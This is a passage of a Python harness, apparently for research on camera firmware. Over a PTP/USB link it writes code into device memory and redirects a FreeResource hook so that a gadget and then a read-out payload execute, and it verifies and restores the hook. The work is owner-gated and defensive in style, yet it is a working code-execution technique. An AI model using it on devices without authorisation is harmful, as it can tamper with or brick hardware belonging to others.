        add("the free-head ring closes: slot[i].free_head = i==0 ? F0 : slot[i-1].node",
            all(free_heads[i] == (t(0x00) if i == 0 else slots[i - 1][0])
                for i in range(k)),
            "; ".join(f"slot{i} {free_heads[i]:#x}" for i in range(k)))
        sparse_breaks = [i for i in range(k - 1) if slots[i][1] != slots[i + 1][0]]
        add("the in-use next chain is contiguous (SPARSE runs are reported, not failed)",
            not sparse_breaks,
            f"breaks after slot(s) {sparse_breaks}" if sparse_breaks else "contiguous",
            hard=False)

    hard_failed = [c["name"] for c in checks if c["hard"] and not c["ok"]]
    if n == 0:
        # T-245 section 8: the event did not reach FreeResource, or the hook was
        # not reached -> INCONCLUSIVE.  A written slot with a seed counter is an
        # inconsistency, not an empty capture -> ANOMALY.
        label = "INCONCLUSIVE" if untouched else "ANOMALY"
    elif not hard_failed:
        label = "PASS"
    elif magic != RO_MAGIC and (zero_slots or zero_trailer or ring_absent):
        label = "INCONCLUSIVE"
    else:
        label = "ANOMALY"
    return {"label": label, "checks": checks, "hard_failed": hard_failed,
            "counter": counter, "n": n, "index": index, "last": last,
            "magic": magic, "sparse": sparse_breaks}


def _round_body_readout(link: "Link", state: dict[str, bool], confirm=None) -> int:
    """The T-245 read-out round: merged pop, then the payload pop + the sweep.

    P0 baseline (family, heads, placement AND output-region stability double-
    reads, COLDDATA tail) -> P1 18 code + 26 output pre-state writes, each
    verified by read-back -> P2 the merged pop (the free must happen; the
    counter, MAGIC and slots must NOT move) -> P3 the payload pop and the
    read-back sweep -> P4 final reads.  Every abort restores and logs the family
    first (T-244 discipline); the family is restored before every reseat cue.
    """

    def write_hook(words: list[int]) -> bool:
        state["hook_dirty"] = True      # dirty until a read-back proves otherwise
        code, _ = link.write16(HOOK_OFF, words)
        code2, params = link.read16(HOOK_OFF)
        ok = code == 0x2001 and code2 == 0x2001 and list(params[1:5]) == list(words)
        state["hook_dirty"] = not ok
        return ok

    def restore() -> bool:
        ok = write_hook(FAMILY)
        log("RESTORE +0x890 hook family: "
            + ("PASS - read back as the installed family" if ok else
               "FAIL - the slot did not read back as the installed family"))
        return ok

    def install(target: int, label: str) -> bool:
        ok = write_hook(hook_block(target))
        log(f"{label}: {'installed' if ok else 'FAILED'}")
        return ok

    def read_block(off: int):
        code, params = link.read16(off)
        if code != 0x2001 or len(params) != 5:
            return None
        return tuple(int(w) & 0xFFFFFFFF for w in params[1:5])

    def read_blocks(off: int, count: int):
        out = []
        for i in range(count):
            b = read_block(off + 16 * i)
            if b is None:
                return None
            out.append(b)
        return out

    def read_heads():
        b = read_block(RO_HEADS_OFF)
        return None if b is None else (b[0], b[1])

    def read_state():
        b = read_block(RO_STATE_OFF)
        return None if b is None else tuple(b)

    def code_blocks_ok(label: str) -> bool:
        got = read_blocks(RO_A_OFF, RO_CODE_BLOCKS)
        want = [tuple(b) for b in readout_install_blocks()]
        ok = got is not None and got == want
        log(f"{label}: {'PASS' if ok else 'FAIL'} - the 18 code blocks "
            f"{'are' if ok else 'are NOT'} the T-245 image")
        return ok

    def freshness(label: str) -> bool:
        want = readout_install_blocks()
        b0 = read_block(RO_A_OFF)
        b1 = read_block(RO_A_OFF + 16 * (RO_CODE_BLOCKS - 1))
        ok = b0 == tuple(want[0]) and b1 == tuple(want[-1])
        log(f"{label}: code freshness {'PASS' if ok else 'FAIL'}")
        return ok

    def fail(code: int, msg: str, restore_first: bool = True) -> int:
        log(f"ABORT: {msg}")
        if not restore_first:
            return code
        hook_now = read_block(HOOK_OFF)
        if hook_now is None or hook_now != tuple(FAMILY):
            if not restore():
                log("ABORT: the restore after the abort failed - do NOT reseat until the "
                    "+0x890 slot is verified restored")
                return RC_RO_RESTORE_FAILED
            log("abort path: the hook family is restored and verified")
        return code

    pre = [tuple(b) for b in readout_prestate_blocks()]

    # -- P0 baseline ---------------------------------------------------------
    hook0 = read_block(HOOK_OFF)
    if hook0 != tuple(FAMILY):
        return fail(RC_RO_BASELINE_HOOK, "the baseline hook block is not the installed family",
                    restore_first=False)
    heads0 = read_heads()
    if heads0 is None:
        return fail(RC_RO_BASELINE_HEADS, "the baseline heads read failed",
                    restore_first=False)
    log(f"baseline heads: free {heads0[0]:#010x}, in-use {heads0[1]:#010x}")

    c1 = read_block(RO_A_OFF)
    t1 = read_block(RO_A_OFF + 16 * (RO_CODE_BLOCKS - 1))
    _ = read_block(HOOK_OFF)
    c2 = read_block(RO_A_OFF)
    t2 = read_block(RO_A_OFF + 16 * (RO_CODE_BLOCKS - 1))
    if c1 is None or t1 is None or c2 is None or t2 is None or c1 != c2 or t1 != t2:
        return fail(RC_RO_STABILITY,
                    "the placement is not stable (the first/last block changed between reads)",
                    restore_first=False)
    log("placement stable: " + " ".join(f"{w:08X}" for w in t1))

    o1 = read_blocks(RO_OUT_OFF, RO_OUT_BLOCKS)
    _ = read_block(HOOK_OFF)
    o2 = read_blocks(RO_OUT_OFF, RO_OUT_BLOCKS)
    if o1 is None or o2 is None or o1 != o2:
        return fail(RC_RO_STABILITY,
                    "the output region is not stable (the 26-block reads differ)",
                    restore_first=False)
    if list(o1) == pre:
        log("output region: already holds the P1 pre-state (a previous round ran)")
    elif all(w == 0 for b in o1 for w in b):
        log("output region: all-zero (fresh state)")
    else:
        log("WARNING: the output region holds non-zero data that is neither all-zero nor "
            "the P1 pre-state; P1 overwrites it (T-245 section 4.5: the stability read is "
            "the live guard, not ownership)")
    tail0 = read_block(RO_TAIL_OFF)
    if tail0 is None:
        return fail(RC_RO_READBACK, "the baseline COLDDATA tail read failed", restore_first=False)
    log(f"baseline COLDDATA tail: {tail0[0]:#010x} (byte-14 health)")

    # -- P1 the code and the output pre-state --------------------------------
    for i, blk in enumerate(readout_install_blocks()):
        code, _ = link.write16(RO_A_OFF + 16 * i, blk)
        if code != 0x2001:
            return fail(RC_RO_CODE_WRITE, f"code block {i} write failed ({code:#06x})",
                        restore_first=False)
    if not code_blocks_ok("P1 code verify"):
        return fail(RC_RO_CODE_WRITE, "the code read-back is not the T-245 image",
                    restore_first=False)
    for i, blk in enumerate(readout_prestate_blocks()):
        code, _ = link.write16(RO_OUT_OFF + 16 * i, blk)
        if code != 0x2001:
            return fail(RC_RO_OUT_WRITE, f"output block {i} write failed ({code:#06x})",
                        restore_first=False)
    got = read_blocks(RO_OUT_OFF, RO_OUT_BLOCKS)
    if got is None or [tuple(b) for b in got] != pre:
        return fail(RC_RO_OUT_WRITE, "the output pre-state did not read back",
                    restore_first=False)
    log(f"P1: {RO_CODE_BLOCKS} code + {RO_OUT_BLOCKS} output blocks written and verified")

    # -- P2 the merged pop: the payload must NOT run -------------------------
    if not install(MERGED_GADGET, f"merged gadget {MERGED_GADGET:#010x}"):
        return RC_RO_MERGED_INSTALL
    if not freshness("post-install freshness"):
        return fail(RC_RO_STABILITY, "the code freshness re-read failed after the hook install")
    heads_pre = read_heads()
    log(f"pre-merged-pop heads: {heads_pre}")
    _pause("OWNER: remove the card now (card-OUT); the merged pop runs DCCSW then ICIALLU",
           link, confirm)
    heads_post = read_heads()
    log(f"post-merged-pop heads: {heads_post}")
    if heads_pre is None or heads_post is None or heads_pre == heads_post:
        return fail(RC_RO_MERGED_NO_FREE,
                    f"the heads did not move at the merged pop (pre={heads_pre}, "
                    f"post={heads_post}) - the merged invocation did not run")
    st = read_state()
    out = read_blocks(RO_OUT_OFF, RO_OUT_BLOCKS)
    if st is None or out is None:
        return fail(RC_RO_READBACK, "a post-merged-pop read failed")
    if st != (RO_SEED, 0, 0, 0):
        return fail(RC_RO_MERGED_COUNTER,
                    f"the payload state moved during the merged pop ({st}); it must stay "
                    f"({RO_SEED:#010x}, 0, 0, 0)")
    if [tuple(b) for b in out] != pre:
        return fail(RC_RO_MERGED_OUTPUT,
                    "the output region changed at the merged pop - the payload must not "
                    "have run (the hook never held it)")
    if not code_blocks_ok("post-merged-pop code"):
        return fail(RC_RO_MERGED_OUTPUT, "the code changed at the merged pop")
    if not restore():
        log("ABORT: restore after the merged pop failed - do NOT reseat until the +0x890 "
            "slot is verified restored")
        return RC_RO_MERGED_RESTORE
    _pause("OWNER: reinsert the card; wait for the mount to settle", link, confirm)
    out = read_blocks(RO_OUT_OFF, RO_OUT_BLOCKS)
    if out is None or [tuple(b) for b in out] != pre:
        return fail(RC_RO_MERGED_POST_MOUNT,
                    "the output region changed after the mount (ANOMALY per T-245 section 8)")

    # -- P3 the payload pop and the read-back sweep --------------------------
    if not code_blocks_ok("pre-payload code"):
        return fail(RC_RO_PAYLOAD_CODE, "the code is not the image before the payload pop")
    if not install(RO_A_VA, "read-out payload"):
        return RC_RO_PAYLOAD_INSTALL
    if not freshness("post-install freshness"):
        return fail(RC_RO_STABILITY, "the code freshness re-read failed after the payload install")
    heads_pre = read_heads()
    log(f"pre-payload heads (the trailer F0/U0 reference): {heads_pre}")
    _pause("OWNER: remove the card now (the read-out payload runs once per freed node)",
           link, confirm)
    st = read_state()
    out = read_blocks(RO_OUT_OFF, RO_OUT_BLOCKS)
    heads_post = read_heads()
    tail1 = read_block(RO_TAIL_OFF)
    log(f"post-payload heads: {heads_post}")
    log(f"post-payload state: counter {st[0]:#010x}, index {st[1]}, last {st[2]:#010x}"
        if st is not None else "post-payload state: read failed")
    if heads_pre is None or heads_post is None or heads_pre == heads_post:
        return fail(RC_RO_PAYLOAD_NO_FREE,
                    f"the heads did not move at the payload pop (pre={heads_pre}, "
                    f"post={heads_post}) - the hook did not run")
    if not code_blocks_ok("payload post-pop code"):
        return fail(RC_RO_PAYLOAD_CODE, "the code changed at the payload pop")
    if st is None or out is None or tail1 is None:
        return fail(RC_RO_READBACK, "a post-payload read failed")
    sweep = readout_sweep(st, [list(b) for b in out], heads_pre)
    for c in sweep["checks"]:
        log(f"SWEEP {'PASS' if c['ok'] else 'FAIL'}  {c['name']}"
            + (f"  ({c['detail']})" if c["detail"] else ""))
    log(readout_result_line(sweep))
    result_rc = {"PASS": 0, "INCONCLUSIVE": RC_RO_INCONCLUSIVE,
                 "ANOMALY": RC_RO_ANOMALY}[sweep["label"]]
    post_state, post_out = st, out
    log(f"post-payload COLDDATA tail: {tail1[0]:#010x}")
    if not restore():
        log("ABORT: final restore failed - do NOT reseat until the hook is verified")
        return RC_RO_PAYLOAD_RESTORE
    _pause("OWNER: reinsert the card", link, confirm)
    out2 = read_blocks(RO_OUT_OFF, RO_OUT_BLOCKS)
    if out2 is None or out2 != post_out:
        log("ABORT: the output region changed after the reseat (ANOMALY per T-245 section 8)")
        return RC_RO_PAYLOAD_POST_MOUNT
    log("post-mount output: unchanged from the post-pop capture")

    # -- P4 final reads and the classification -------------------------------
    st2 = read_state()
    hook1 = read_block(HOOK_OFF)
    heads1 = read_heads()
    tail2 = read_block(RO_TAIL_OFF)
    log(f"final state: counter {st2[0]:#010x}, index {st2[1]}, last {st2[2]:#010x}"
        if st2 is not None else "final state: read failed")
    log("final hook block: "
        + (" ".join(f"{w:08X}" for w in hook1) if hook1 is not None else "read failed"))
    log(f"final heads: {heads1}")
    rc = result_rc
    if st2 != post_state:
        log("ANOMALY: the counter/state moved after the reseat - the payload must not "
            "have run again")
        rc = RC_RO_ANOMALY
    if hook1 != tuple(FAMILY):
        log("ANOMALY: the final hook block is not the installed family")
        rc = RC_RO_FINAL
    if tail2 != tail0:
        # The COLDDATA tail is a health observation, not part of the T-245
        # section 8 outcome list; report a change but do not reclassify the round.
        log(f"NOTE: the COLDDATA tail block changed during the round "
            f"({tail0[0]:#010x} -> {tail2[0]:#010x}); compare it before the next round")
    return rc


def _cleanup(link: "Link", state: dict[str, bool], rc: int) -> int:
    """Restore-first cleanup.  Never exits silently on an unverified hook."""
    if state.get("hook_dirty"):
        log("cleanup: the +0x890 hook is dirty — attempting the family restore")
        old = link.retries
        link.retries = max(old, CLEANUP_RETRIES)
        try:
            ok = restore_hook(link)
        except LinkLost as exc:
            ok = False
            log(f"cleanup: the restore could not reach the camera: {exc}")
        except Exception as exc:
            ok = False
            log(f"cleanup: the restore attempt failed: {exc}")
        finally:
            link.retries = old
        state["hook_dirty"] = not ok
        if ok:
            log("cleanup: the installed hook family was restored and verified")
        else:
            log("WARNING: the hook could NOT be verified restored — the +0x890 slot may "
                "still hold a host target.  Do NOT reseat, power-cycle or re-run until "
                "the slot reads back as the installed family.")
            if rc == 0:
                rc = EXIT_CLEANUP_FAILED
    try:
        link.close_session()
    except Exception:
        pass
    link.close()
    return rc


def run_live(restore_only: bool, merged: bool = False,
             readout: bool = False) -> int:
    mod = _load_writer()
    link = Link(factory=mod.PtpUsb, port_reset=_usb_port_reset, log_fn=log)
    try:
        try:
            link.reconnect("startup: reset the port and open a fresh session")
        except LinkLost as exc:
            log(f"ABORT: cannot open the camera: {exc}")
            return 3
        if restore_only:
            try:
                if restore_hook(link):
                    log("restore: PASS")
                    return 0
                log("restore: CHECK MANUALLY")
                return 1
            except LinkLost as exc:
                log(f"ABORT: the restore could not reach the camera: {exc}")
                return 4
        return run_round(link, merged=merged, readout=readout)
    finally:
        try:
            link.close_session()
        except Exception:
            pass
        link.close()

def main() -> int:
    ap = argparse.ArgumentParser(description="T-236 payload round (owner-gated; dry-run default)")
    ap.add_argument("--plan", action="store_true", help="print every command; send nothing")
    ap.add_argument("--check-image", action="store_true", help="verify the payload bytes/SHA/literals")
    ap.add_argument("--merged", action="store_true",
                    help="select the T-241 two-pop variant (0x40002740, unreferenced code); "
                         "default is the validated three-pop round")
    ap.add_argument("--readout", action="store_true",
                    help="select the T-245 read-out variant (280-byte payload, merged pop + "
                         "payload pop + the read-back sweep); mutually exclusive with --merged")
    ap.add_argument("--run", action="store_true", help="execute the live round (requires the gate flag)")
    ap.add_argument("--restore", action="store_true", help="write the installed hook family back")
    ap.add_argument("--i-understand-this-is-owner-gated", action="store_true",
                    help="required with --run/--restore: Phase B needs explicit owner approval")
    args = ap.parse_args()

    if args.merged and args.readout:
        print("REFUSING: --merged and --readout select different rounds; choose one")
        return 2
    if args.plan or args.check_image:
        rc = 0
        if args.check_image:
            rc |= _check_image()
            if args.readout:
                rc |= _check_image_readout()
        if args.plan:
            rc |= plan_readout() if args.readout else (
                plan_merged() if args.merged else plan())
        return rc
    if args.run or args.restore:
        if not args.i_understand_this_is_owner_gated:
            print("REFUSING: --run/--restore requires --i-understand-this-is-owner-gated")
            print("T-236 is static; Phase B needs an explicit owner go recorded on XHF-409.")
            return 2
        return run_live(args.restore and not args.run, merged=args.merged,
                        readout=args.readout)
    ap.print_help()
    return 2

if __name__ == "__main__":
    sys.exit(main())
